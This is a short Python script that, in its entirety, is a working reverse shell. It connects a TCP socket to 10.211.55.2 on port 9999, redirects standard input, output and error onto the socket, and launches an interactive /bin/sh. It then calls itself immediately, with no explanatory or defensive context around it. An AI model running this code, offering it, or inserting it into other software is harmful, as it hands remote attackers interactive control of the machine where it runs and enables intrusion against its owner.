import socket, subprocess, os

def reverse_shell(ip, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((ip, port))
    os.dup2(s.fileno(), 0)   # stdin
    os.dup2(s.fileno(), 1)   # stdout
    os.dup2(s.fileno(), 2)   # stderr
    subprocess.call(["/bin/sh", "-i"])

reverse_shell("10.211.55.2", 9999)
